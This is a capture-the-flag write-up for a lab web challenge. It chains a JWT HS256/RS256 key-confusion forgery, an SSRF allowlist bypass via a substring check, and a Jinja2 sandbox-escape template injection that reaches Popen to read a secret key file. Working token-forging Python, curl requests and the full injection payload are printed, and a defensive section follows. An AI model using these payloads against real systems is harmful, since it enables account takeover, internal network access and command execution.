# Status Quo — a published JWKS, an HS256 forgery, and an allowlist that only asks whether a string appears

| | |
|---|---|
| **Competition** | ADF CSA Cyber Skills Challenge 2026 (CSC) |
| **Mission** | Trust Exploited |
| **Category** | Web Exploitation (WX) |
| **Difficulty** | Proficient · 210 pts |
| **Target** | `http://10.0.58.102:5000` — Gunicorn / Flask, "StatusForge" report gateway |
| **Flag** | `FLAG{a3f8c2e1d4b7096a5e2f1c8d3b4e7f90}` |

**Print edition:** [`pdf/status-quo.pdf`](../pdf/status-quo.pdf)

## TL;DR

StatusForge is a Flask report-generation gateway whose admin "preview" endpoint fetches a
user-supplied URL and renders the result. Three flaws chain to code execution. The app publishes its
**RSA public key** at `/.well-known/jwks.json` and its verifier accepts `HS256`, so the public key
becomes the HMAC secret and an admin token is a forgery; `GET /api/profile` then answers
`{"role":"admin","username":"admin"}`. The SSRF guard is `if allowed not in source_url` — a raw
substring test on the whole URL, never parsed — so the allowed name only has to appear *somewhere*,
and it can ride in a query parameter while the real destination stays `render-internal:8000`. That
internal renderer runs Jinja2 with a debug carve-out that whitelists `__mro__` and
`__subclasses__`, so `''.__class__.__mro__[1]` reaches `object` and `Popen`, and
`cat /srv/secrets/manifest.key` returns `FLAG{a3f8c2e1d4b7096a5e2f1c8d3b4e7f90}`.

The expensive part was not any of that. It was spending days brute-forcing **65.9 million** candidate
allowlist tokens — every subdomain list, `rockyou`, the full four- and five-character alphanumeric
spaces — when the token was `status.statusforge.local`: an author-chosen string built from the
challenge's own name. The gate rejected everything uniformly, and we kept scaling the corpus instead
of changing its vocabulary.

## The brief

> Tindermark Systems presents itself as a mid-size developer-tooling company, but the taskforce has
> placed it among the Relay's vendor fronts — the software firms that quietly build and sign for The
> Broadcaster. Its internal status and reporting platform, StatusForge, grew an admin report preview
> feature in a rushed release that never got its security review, and that preview reaches further
> into the reporting backend than Tindermark would like anyone to know.
>
> Your handler, ANCHOR, has cleared the job under the mandate covering Broadcaster-run infrastructure.
> The internal reporting service maintains a cryptographic signing manifest at a protected path inside
> the reporting backend — the key that lets Tindermark vouch for the Relay's paperwork. Recover the
> key from that file. The platform exposes an HTTP API on TCP port 5000; the report preview workflow
> can reach the internal renderer at `render-internal:8000`, where render jobs use
> `/jobs/render?template=TEXT`. Begin by understanding how the authentication model is constructed.
>
> **Objective:** recover the key from the signing manifest file. **Flag format:**
> `FLAG{[0-9a-f]{32}}` — submit the raw value recovered from the manifest key file.

**Skills:** Web Exploitation (WX) · **Est. time:** 120 min · **Category:** Penetration ·
**Proficiency:** Proficient · **Points:** 210

## What we were looking at

| Item | Detail |
|---|---|
| Target | `http://10.0.58.102:5000` |
| Service | Gunicorn / Flask (`/health` → `{"service":"statusforge-web","status":"ok"}`) |
| Surface | `/api/status`, `/api/profile`, `/report*`, `/api/reports/preview`, `/.well-known/jwks.json` |
| Internal topology | `api-gateway`, `auth-service`, `report-renderer` (from `/api/status`) |
| Credentials | none needed — the signing key is published and the token is forged |
| Flag-bearing artefact | `/srv/secrets/manifest.key` inside the renderer container |

Tindermark Systems is the mid-size developer-tooling firm the taskforce classifies as a Relay vendor
front — one of the software companies that quietly builds and signs for The Broadcaster. StatusForge
is its internal status-and-reporting platform, and the admin "report preview" feature is the piece
that shipped in a rush release without a security review. The service describes itself in three
parts: a public web tier, an auth service that issues and verifies tokens, and a renderer that does
the actual work of assembling a report from an internal-only address. Everything worth having — the
cryptographic signing manifest at `/srv/secrets/manifest.key` — sits behind the renderer; the web
tier is only a gate.

## Chain at a glance

```text
 [1] http://<ip>:5000   StatusForge (Gunicorn/Flask)
      │  GET /.well-known/jwks.json  →  RSA public key + kid "statusforge-2026-key1"
      │  verifier accepts alg=HS256 and HMACs with the SPKI PEM (trailing newline kept)
      │  → forged token with role=admin ; GET /api/profile → {"role":"admin"}
      ▼
 [2] GET /api/reports/preview?source_url=…
      │  guard: `if "status.statusforge.local" not in source_url: 403`  ← substring, not parsed
      │  payload: http://render-internal:8000/jobs/render?template=<SSTI>&s=status.statusforge.local
      ▼
 [3] render-internal:8000   Jinja2 SandboxedEnvironment with a debug carve-out
      │  __base__ blocked, __mro__ allowed → ''.__class__.__mro__[1].__subclasses__() → Popen
      └─▶ cat /srv/secrets/manifest.key → FLAG{a3f8c2e1d4b7096a5e2f1c8d3b4e7f90}
```

## Reconnaissance

1. Confirm the service and read its self-description.

```bash
$ curl -s http://10.0.58.102:5000/health
{"service":"statusforge-web","status":"ok"}
$ curl -s http://10.0.58.102:5000/api/status
{"services":["api-gateway","auth-service","report-renderer"], ...}
```

**Read:** three internal service names, one of which — `report-renderer` — is where a rendering
bug would live.

2. Take the free key material.

```bash
$ curl -s http://10.0.58.102:5000/.well-known/jwks.json
{"keys":[{"kid":"statusforge-2026-key1","kty":"RSA","alg":"RS256","use":"sig","n":"…","e":"AQAB"}]}
```

**Read:** a verification key published anonymously, with a stable `kid`. If the verifier is not
pinned to `RS256`, this key is also a signing key.

3. Probe the interesting endpoint with and without a token.

```bash
$ curl -si http://10.0.58.102:5000/api/reports/preview?source_url=http://127.0.0.1:5000/health | head -3
HTTP/1.1 401 UNAUTHORIZED
$ curl -si -H "Authorization: Bearer <anything>" \
    'http://10.0.58.102:5000/api/reports/preview?source_url=http://127.0.0.1:5000/health' | head -3
HTTP/1.1 403 FORBIDDEN   {"error":"source not in allowed network"}
```

**Read:** authorisation is checked **before** the URL guard — a bad token is `401`, a good token with
a bad URL is `403`. The guard, not the auth, is the gate to break second.

## The investigation

**Phase 1 — the auth model fell immediately.** We built the JWKS RSA key into an SPKI PEM (the
base64 body wrapped at 64 columns, with the trailing newline the serializer emits), signed an
`HS256` token over it, and sent it to `/api/profile`:

```bash
$ curl -s -H "Authorization: Bearer <forged>" http://10.0.58.102:5000/api/profile
{"role":"admin","username":"admin"}
```

That was the useful part of the first hour: a `200` with `role: admin` is a *hard* signal. From that
point every remaining failure was provably the URL guard and not authorisation, which stopped us
re-litigating the auth model for the rest of the challenge.

**Phase 2 — we proved the guard was a naive substring test.** Three measurements, all cheap:

- **Identical rejections.** Every rejected URL returned byte-identical `403 {"error":"source not in
  allowed network"}` — no per-host wording, no per-scheme variation.
- **Timing parity.** Median response delta between a plausible allowlisted host and a
  definitely-nonexistent one was **−0.15 ms** — i.e. noise. A guard that resolved DNS or opened a
  socket before rejecting would show hundreds of milliseconds of difference on the nonexistent host.
- **Fast rejects.** Rejection arrived before any DNS or TCP activity attributable to the target.

The conclusion was correct and stated plainly in our notes: the check is `allowed not in source_url`
— a substring test over the raw string, no parsing, no resolution. We then made the mistake that cost
us the challenge.

**Phase 3 — 65.9 million needles.** Believing the token must be a *hostname or an IP*, we
brute-forced the token itself through the endpoint, treating any response other than the standard
`403` as a hit:

| Corpus | Size |
|---|---|
| Subdomain wordlists (subdomains-top1million, raft, assetnote-style lists) | ~1.1 M |
| `rockyou.txt` | 14.3 M |
| Full 4-character alphanumeric space | 14.8 M |
| Full 5-character alphanumeric space | ~35 M |
| Private/loopback/CGNAT address ranges | ~0.2 M |

**65.9 M requests, zero non-`403` responses.** The natural conclusion — "the value is unguessable, or
the environment variable was never set" — was wrong, and it is the kind of wrong that feels like a
result.

**Phase 4 — the vocabulary, not the corpus, was the problem.** The token was
`status.statusforge.local`. It is derived from the challenge's own name: *Status Quo* → **Status**Forge
→ `status.statusforge.local`. No generic wordlist contains it because it is not a word — it is a
sentence fragment about *this* service. Themed vocabulary found it immediately.

**Phase 5 — the bypass is a query parameter.** Because the guard only asks whether the string appears
anywhere, the destination and the token are independent:

```text
real destination : http://render-internal:8000/jobs/render?template=<SSTI>
allowlist token  : &s=status.statusforge.local
```

The authority stays `render-internal:8000` — an internal name the web tier can reach and we cannot —
and the permitted-looking string rides along as a harmless parameter.

**Phase 6 — the renderer sandbox had a debug carve-out.** The renderer builds Jinja2 templates in a
`SandboxedEnvironment`, but the whitelist grants `__class__`, `__mro__` and `__subclasses__` (a
debugging allowance). `__base__` is blocked; `__mro__` is not — and `''.__class__.__mro__[1]` is
`object`, whose subclasses include `subprocess.Popen`. No `__globals__` detour required:

```jinja
{% for c in ''.__class__.__mro__[1].__subclasses__() %}
  {% if c.__name__ == 'Popen' %}
    {{ c('cat /srv/secrets/manifest.key', shell=True, stdout=-1, stderr=-1).communicate()[0].decode() }}
  {% endif %}
{% endfor %}
```

## What didn't work

| Attempt | Result | What it ruled out |
|---|---|---|
| 65.9 M brute-forced allowlist tokens (subdomain lists, `rockyou`, 4- and 5-char alphanumeric, private ranges) | zero non-`403` | that the token was generic, random, or an address — it is narrative-derived |
| Trusting timing to find the token | −0.15 ms median delta | that the guard resolved DNS or connected before rejecting; it only read the string |
| Setting `source_url` to the renderer with no token at all | `401` | that the URL guard fired first — auth is checked before it |
| `''.__class__.__base__.__subclasses__()` in the template | blocked by the sandbox | that `__base__` was reachable; `__mro__` is the way in |
| Re-reading the SSRF guard as "it must parse the URL somehow" | identical `403`s, no variance | that there was a second, smarter check to find |
| Reusing the previous event's WireGuard config to reach the lab | handshake completed, no lab traffic | that the tunnel identity is portable across events |

Two of those rows are the same lesson from opposite ends: the guard told us exactly what it was — a
`in` test — and we still spent days feeding it addresses. And the tunnel row is worth keeping: a
WireGuard config that *authenticates* can still be the *wrong* config, because each event issues its
own identity and address pool.

## The breakthrough

Two shifts, one technical and one methodological.

**Technical:** the anchor string only has to appear somewhere in `source_url`. Once that is explicit,
the SSRF and the allowlist are decoupled — put the destination in the authority and the permitted
string in a query parameter.

**Methodological:** when a gate rejects everything uniformly, the corpus is not the problem — the
*alphabet* is. We were enumerating hosts. The challenge author had enumerated its own story. The
instant we generated candidates from the challenge's vocabulary — mission name, service name, brand,
`<word>.<service>.local` patterns — the guard stopped answering `403`.

The oracle design in Phase 3 was correct and reusable: **any response that differs from the uniform
rejection is a hit** (`502` = allowed token, host unreachable; `200` = allowed token, host reachable).
We had that right for 65.9 M requests. We were simply guessing in the wrong language.

## Exploitation

### Step 1 — forge the admin token from the published key

```python
import json, base64, hmac, hashlib, time, urllib.request

jwks = json.load(urllib.request.urlopen("http://10.0.58.102:5000/.well-known/jwks.json"))
key  = jwks["keys"][0]
n    = int.from_bytes(base64.urlsafe_b64decode(key["n"] + "=" * (-len(key["n"]) % 4)), "big")
e    = int.from_bytes(base64.urlsafe_b64decode(key["e"] + "=" * (-len(key["e"]) % 4)), "big")

pem = spki_pem(n, e)          # SubjectPublicKeyInfo, base64 wrapped at 64 cols, trailing newline kept
b64 = lambda b: base64.urlsafe_b64encode(b).decode().rstrip("=")
hdr = {"alg": "HS256", "typ": "JWT", "kid": key["kid"]}      # "statusforge-2026-key1"
now = int(time.time())
pl  = {"sub": "admin", "username": "admin", "role": "admin", "iat": now, "exp": now + 7200}
signing = b64(json.dumps(hdr, separators=(",", ":")).encode()) + "." + \
          b64(json.dumps(pl,  separators=(",", ":")).encode())
sig = b64(hmac.new(pem.encode(), signing.encode(), hashlib.sha256).digest())
print(signing + "." + sig)
```

```bash
$ curl -s -H "Authorization: Bearer <forged>" http://10.0.58.102:5000/api/profile
{"role":"admin","username":"admin"}
```

Two details decide success: the PEM must be the **exact bytes** the app publishes/derives (including
the trailing newline), and the `kid` should be present — some verifiers branch on it, and a token that
works without `kid` may fail with it, so test both.

### Step 2 — put the allowed string in a query parameter

```bash
SSTI='{% for c in "".__class__.__mro__[1].__subclasses__() %}{% if c.__name__=="Popen" %}{{ c("cat /srv/secrets/manifest.key",shell=True,stdout=-1,stderr=-1).communicate()[0].decode() }}{% endif %}{% endfor %}'

python3 - <<'PY' > /tmp/url.txt
import urllib.parse as u
ssti = open('/tmp/ssti.txt').read()
inner = "http://render-internal:8000/jobs/render?template=" + u.quote(ssti, safe="") \
        + "&s=status.statusforge.local"
print(u.quote(inner, safe=""))
PY

curl -s -H "Authorization: Bearer <forged>" \
     "http://10.0.58.102:5000/api/reports/preview?source_url=$(cat /tmp/url.txt)"
```

The `&s=status.statusforge.local` is inert to the renderer and load-bearing to the guard: the string
appears, so the check passes; the real authority was never `status.statusforge.local`.

### Step 3 — read the manifest key through the renderer

The response carries the rendered output of the internal job:

```json
{"content":"{\"output\":\"FLAG{a3f8c2e1d4b7096a5e2f1c8d3b4e7f90}\"}","status_code":200}
```

## Capturing the flag

```text
$ curl -s -H "Authorization: Bearer <forged>" \
    "http://10.0.58.102:5000/api/reports/preview?source_url=http%3A%2F%2Frender-internal%3A8000%2F…"
{"content":"{\"output\":\"FLAG{a3f8c2e1d4b7096a5e2f1c8d3b4e7f90}\"}","status_code":200}
```

One `FLAG{...}` value, read from `/srv/secrets/manifest.key` by the renderer's own process — the
same execution context the app uses to assemble reports.

## How we solved it — reasoning

The honest account of this one is a correct diagnosis followed by a wrong generalisation.

1. **We got a hard signal first.** `/api/profile` returning `{"role":"admin"}` meant the auth model
   was comprehensively broken. Everything afterwards was the URL guard, and we never had to revisit
   that assumption — which is exactly why it was worth establishing early.
2. **We diagnosed the guard correctly.** Timing parity (−0.15 ms), identical bodies, and rejection
   before DNS all pointed to a raw substring test. The diagnosis was right; it just was not the
   binding constraint.
3. **We over-generalised from "substring" to "hostname".** A substring test says nothing about the
   *shape* of the string. We assumed an address and spent days confirming that addresses fail.
4. **The error was vocabulary, not volume.** 65.9 M needles is a lot of work to spend on a question
   the challenge had already answered in its own name. The token was `status.statusforge.local`: the
   service's own hostname, built from its brand.
5. **The oracle was the right design.** Uniform rejection is a weak oracle, but "anything that is not
   the uniform rejection is a hit" is exactly correct. When a weak oracle has produced nothing after
   millions of queries, change the generator, not the oracle.
6. **The sandbox lesson is small and reusable.** Whitelists that allow `__mro__`/`__subclasses__` but
   block `__base__` are bypassed by index: `''.__class__.__mro__[1]` is `object`.
7. **Infrastructure hygiene matters at the end of a long run.** Each FifthDomain *event* issues its
   own WireGuard identity; a stale config still handshakes and routes `10.0.0.0/16`, but no lab
   traffic passes. Diffing the tunnel identity against the event's own VPN download fixed a "target is
   down" that was never the target.

**What we would do differently:** when a gate rejects everything uniformly, stop scaling the corpus
and change its alphabet — enumerate the challenge's own nouns (mission name, brand, service name,
`<brand>.local`, `<service>.<brand>.local`, keys from the app's own JS/config) *before* touching
generic wordlists. And when a lab looks unreachable, check the tunnel identity before suspecting the
target.

## Traps and gotchas

- **Auth is checked before the allowlist**: bad token → `401`, valid token + bad URL → `403`. You
  cannot probe the guard without a token.
- **The `kid` changes verifier behaviour.** Header `kid` can push the verifier down a key-object path
  where `HS256` is refused; test the forged token with and without it.
- **The PEM bytes must match exactly** — including the trailing newline and 64-column wrapping. An
  HMAC over a re-serialised key silently produces a valid-looking but rejected token.
- **`__base__` is blocked, `__mro__` is not.** Use `''.__class__.__mro__[1]` to reach `object`.
- **`Popen` wants `shell=True, stdout=-1`** in this sandbox; `communicate()[0].decode()` returns the
  bytes as text.
- **The lab IP rotates per restart** — re-check the address before assuming a service died.
- **Do not scale a uniform-rejection oracle with generic wordlists.** Change the vocabulary first.

## Defending against this

- **Pin the algorithm to the key.** Resolve `kid` to an in-memory key set and refuse `HS256` when the
  key is an RSA public key; never let published verification material become HMAC secret material.
- **Publish only what must be public**, and rotate the key if it has ever been usable as a secret.
- **Parse the URL, do not search it.** Compare scheme + resolved host (+ port) against an allowlist;
  a substring test on the whole string is bypassable with a query parameter.
- **Resolve and re-check** after redirects, and pin the destination host rather than trusting the
  caller's string.
- **Treat the renderer as untrusted.** No filesystem access, no `Popen` in scope, and no
  `__class__`/`__mro__`/`__subclasses__` carve-outs in the sandbox whitelist.
- **Keep secrets out of the renderer's reachable filesystem** — a manifest key readable by the
  rendering user is a single template away from disclosure.

## Appendix — request/response transcript

```text
GET  /.well-known/jwks.json          200  RSA key, kid=statusforge-2026-key1
GET  /api/status                     200  api-gateway, auth-service, report-renderer
GET  /api/profile  (no token)        401
GET  /api/profile  (forged HS256)    200  {"role":"admin","username":"admin"}
GET  /api/reports/preview?… (no tok) 401
GET  /api/reports/preview?… (tok, 127.0.0.1)   403  {"error":"source not in allowed network"}
GET  /api/reports/preview?source_url=http://render-internal:8000/jobs/render?template=…&s=status.statusforge.local
                                     200  {"content":"{\"output\":\"FLAG{a3f8c2e1d4b7096a5e2f1c8d3b4e7f90}\"}"}
```

| Artefact | Value |
|---|---|
| Signing key (public) | `/.well-known/jwks.json`, `kid` `statusforge-2026-key1` |
| Forged scope | `sub=admin`, `role=admin` |
| Allowlist token | `status.statusforge.local` |
| Internal renderer | `render-internal:8000` `/jobs/render` |
| Sandbox carve-out | `__class__`, `__mro__`, `__subclasses__` allowed; `__base__` blocked |
| Flag source | `/srv/secrets/manifest.key` |

## Tags

`jwt`, `algorithm-confusion`, `jwks`, `hs256`, `ssrf`, `allowlist-bypass`, `substring-check`, `ssti`,
`jinja2`, `sandbox-escape`, `rce`, `flask`, `gunicorn`, `wordlist-oracle`, `narrative-vocabulary`,
`fifthdomain`, `adfcsa`, `csc-2026`

---

*Evidence provenance: this write-up reconstructs the engagement on the original CSC lab instance
(`http://10.0.58.102:5000`); instance IPs rotate per deployment and the internal names above
(`render-internal`, `status.statusforge.local`) come from the service's own responses. The flag was
accepted by the platform. The challenge has since been re-published on the ADFCSA 2026 Write-Ups
board.*
